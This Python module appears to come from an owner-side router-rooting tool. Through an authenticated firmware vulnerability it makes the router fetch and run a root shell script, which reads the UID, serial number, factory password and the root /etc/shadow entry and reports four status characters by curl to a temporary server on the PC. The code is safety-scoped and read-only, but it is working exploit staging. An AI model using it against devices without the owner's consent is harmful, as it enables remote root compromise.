"""One-time, narrowly scoped root *diagnosis* via the authenticated RN02 handler.

IMPORTANT: the web handler used to execute this stage is a firmware vulnerability.
Although the stage shell script makes NO persistent changes, the handler may update
router security/MAC filtering state or system logs; never describe the invocation as
fully side-effect-free. Explicit owner consent is required in the GUI.

No arbitrary command input, password reset, firewall changes, SSH host-key changes,
or root secret/hash exfiltration. Results are four one-character status indicators.
"""
from __future__ import annotations

import hashlib
import http.server
import re
import secrets
import threading
import time

from .core import SafetyError, local_ip_for, root_password, strict_identity, validate_target
from .stage import build_payload

# UID: R=root, N=non-root, X=unknown
# SN: M=matches user's SN, N=mismatch, X=unavailable
# FW: M=mkxqimage initial password matches our calculator, N=mismatch, X=unavailable
# SHADOW: P=password hash exists, L=locked, E=empty, X=unavailable/not found
_RESULT = re.compile(r'^[RNX][MNX][MNX][PLEX]$')


def _challenged_hash(challenge: str, secret: str) -> str:
    return hashlib.sha256((challenge + ':' + secret).encode('utf-8')).hexdigest()


def create_probe_script(callback: str, challenge: str, expected_sn_hash: str,
                        expected_password_hash: str) -> bytes:
    """Construct fixed read-only shell script. No untrusted shell arguments allowed.

    The *reference hashes* allow the router to compare values locally without
    disclosing the SN, calculated password or /etc/shadow data to the PC.
    """
    if not re.fullmatch(r'http://(?:10|172|192)\.[0-9.:]+/R[0-9A-F]{32}', callback):
        raise SafetyError('Недопустимый адрес обратного диагностического запроса.')
    if not re.fullmatch('[0-9a-f]{32}', challenge):
        raise SafetyError('Некорректный диагностический идентификатор.')
    for item in (expected_sn_hash, expected_password_hash):
        if not re.fullmatch('[0-9a-f]{64}', item):
            raise SafetyError('Некорректное контрольное значение.')
    script = f'''#!/bin/sh
# Read-only probe; outputs ONLY R/N/X, M/N/X, M/N/X, P/L/E/X.
U=X
S=X
P=X
H=X
[ "$(id -u 2>/dev/null)" = "0" ] && U=R || U=N
if command -v sha256sum >/dev/null 2>&1; then
    V="$(nvram get SN 2>/dev/null)"
    if [ -n "$V" ]; then
        T="$(printf '%s' '{challenge}:'"$V" | sha256sum 2>/dev/null)"
        T=${{T%% *}}
        [ "$T" = '{expected_sn_hash}' ] && S=M || S=N
    fi
    V="$(mkxqimage -I 2>/dev/null)"
    if [ -n "$V" ]; then
        T="$(printf '%s' '{challenge}:'"$V" | sha256sum 2>/dev/null)"
        T=${{T%% *}}
        [ "$T" = '{expected_password_hash}' ] && P=M || P=N
    fi
fi
if [ -r /etc/shadow ]; then
    while IFS=: read -r USER HASH REMAINDER; do
        if [ "$USER" = root ]; then
            case "$HASH" in
                '') H=E ;;
                '!'*|'*'*) H=L ;;
                *) H=P ;;
            esac
            break
        fi
    done < /etc/shadow
fi
/usr/bin/curl -fsS -m 6 -o /dev/null '{callback}/'"$U$S$P$H" >/dev/null 2>&1
'''
    return script.encode('ascii')


class ProbeServer:
    """Serves one stage and accepts one tightly validated callback from router IP."""

    def __init__(self, target_ip: str, serial: str):
        self.target = validate_target(target_ip)
        self.bind = local_ip_for(self.target)
        passwd = root_password(serial)
        challenge = secrets.token_hex(16)
        resource_token = secrets.token_hex(16).upper()
        self.path = '/S' + resource_token
        self.reply_path = '/R' + resource_token
        self.downloaded = threading.Event()
        self.completed = threading.Event()
        self._lock = threading.Lock()
        self._claimed = False
        self.result: str | None = None
        self._sn_digest = _challenged_hash(challenge, serial)
        self._pw_digest = _challenged_hash(challenge, passwd)
        self._challenge = challenge
        owner = self

        class Handler(http.server.BaseHTTPRequestHandler):
            def do_GET(self):
                if self.client_address[0] != owner.target:
                    self.send_error(404)
                    return
                if self.path == owner.path:
                    with owner._lock:
                        if owner._claimed:
                            self.send_error(410)
                            return
                        owner._claimed = True
                    payload = create_probe_script(
                        'http://' + owner.bind + ':' + str(owner.server.server_port) + owner.reply_path,
                        owner._challenge, owner._sn_digest, owner._pw_digest)
                    try:
                        self.send_response(200)
                        self.send_header('Content-Type', 'text/plain; charset=us-ascii')
                        self.send_header('Cache-Control', 'no-store')
                        self.send_header('Content-Length', str(len(payload)))
                        self.end_headers()
                        self.wfile.write(payload)
                        self.wfile.flush()
                        owner.downloaded.set()
                    except OSError:
                        pass
                    return
                prefix = owner.reply_path + '/'
                if self.path.startswith(prefix) and owner.downloaded.is_set():
                    code = self.path[len(prefix):]
                    if not _RESULT.fullmatch(code):
                        self.send_error(400)
                        return
                    with owner._lock:
                        if owner.result is not None:
                            self.send_error(410)
                            return
                        owner.result = code
                    self.send_response(204)
                    self.send_header('Cache-Control', 'no-store')
                    self.end_headers()
                    owner.completed.set()
                    return
                self.send_error(404)

            def log_message(self, *args):
                pass

        try:
            self.server = http.server.ThreadingHTTPServer((self.bind, 0), Handler)
        except OSError:
            raise SafetyError('Не удалось открыть временный HTTP-сервер на выбранном сетевом интерфейсе.') from None
        self.server.daemon_threads = True
        self.thread = threading.Thread(target=self.server.serve_forever, daemon=True)

    @property
    def payload(self) -> str:
        endpoint = f'{self.bind}:{self.server.server_port}'
        return build_payload(endpoint, self.path)

    def __enter__(self):
        self.thread.start()
        return self

    def __exit__(self, *_args):
        self.server.shutdown()
        self.server.server_close()
        self.thread.join(timeout=2)


def interpret_result(code: str) -> tuple[str, ...]:
    if not _RESULT.fullmatch(code):
        raise SafetyError('Получен некорректный диагностический ответ.')
    uid, serial, factory, shadow = code
    return (
        {'R':'Команда действительно выполнена с UID 0 (root).',
         'N':'Команда выполнена НЕ от root. Дальнейшие действия запрещены.',
         'X':'Не удалось подтвердить UID root.'}[uid],
        {'M':'SN из NVRAM совпадает с введённым SN.',
         'N':'SN из NVRAM НЕ совпадает с введённым SN. Пароль по наклейке может быть неверным.',
         'X':'Не удалось сравнить SN (команда nvram или sha256sum недоступна).'}[serial],
        {'M':'mkxqimage -I совпадает с расчётом программы.',
         'N':'mkxqimage -I НЕ совпадает с расчётом программы.',
         'X':'Не удалось проверить mkxqimage -I.'}[factory],
        {'P':'В /etc/shadow имеется поле пароля root (содержимое НЕ считывается на ПК).',
         'L':'Поле пароля root выглядит заблокированным.',
         'E':'Поле пароля root пустое — потенциально опасная конфигурация.',
         'X':'Состояние записи root в /etc/shadow не определено.'}[shadow],
    )


def probe_root(web, admin_password: str, sn: str, cancel: threading.Event,
               on_progress) -> tuple[str, ...]:
    """One authenticated exploit-endpoint request, no retries, no mutation in stage.

    The vulnerable handler itself may change security filter state. Explicit owner
    confirmation is performed by the GUI before this function is invoked.
    """
    strict_identity(web.identity)
    if not web.scheme or not admin_password:
        raise SafetyError('Сначала проверьте модель и введите пароль веб-администратора.')
    if cancel.is_set():
        raise SafetyError('Отменено до начала диагностики.')
    root_password(sn)   # validate only; do not print it or the SN
    web.recheck()
    try:
        web.login(admin_password, allow_legacy=False)
        web.recheck()
        if cancel.is_set():
            raise SafetyError('Отменено до диагностического запроса.')
        with ProbeServer(web.ip, sn) as stage:
            on_progress('Выполняем один диагностический веб-запрос. Без смены пароля и SSH-ключей.')
            try:
                web.activate_request(stage.payload)
            except SafetyError as exc:
                # Only a *sent but ambiguous* request may still have executed.
                # A failed identity recheck or no session MUST stop immediately.
                if 'Запрос завершился неопределённо' not in str(exc):
                    raise
                on_progress('Ответ веб-запроса неопределённый; ожидаем возможный ответ роутера.')
            deadline = time.monotonic() + 24
            while time.monotonic() < deadline:
                if cancel.is_set():
                    raise SafetyError('Прервано после запроса. Автоматический повтор запрещён.')
                if stage.completed.wait(timeout=0.2):
                    if not stage.result or stage.result[0] != 'R':
                        raise SafetyError('Не удалось подтвердить выполнение диагностики от root.')
                    return interpret_result(stage.result)
            if stage.downloaded.is_set():
                raise SafetyError('Диагностический файл получен роутером, но ответ не пришёл. Не повторяйте запрос автоматически.')
            raise SafetyError('Роутер не получил диагностический файл. Возможна блокировка Windows Firewall; ничего не повторяем автоматически.')
    finally:
        web.token = ''  # never retain privileged administrative token
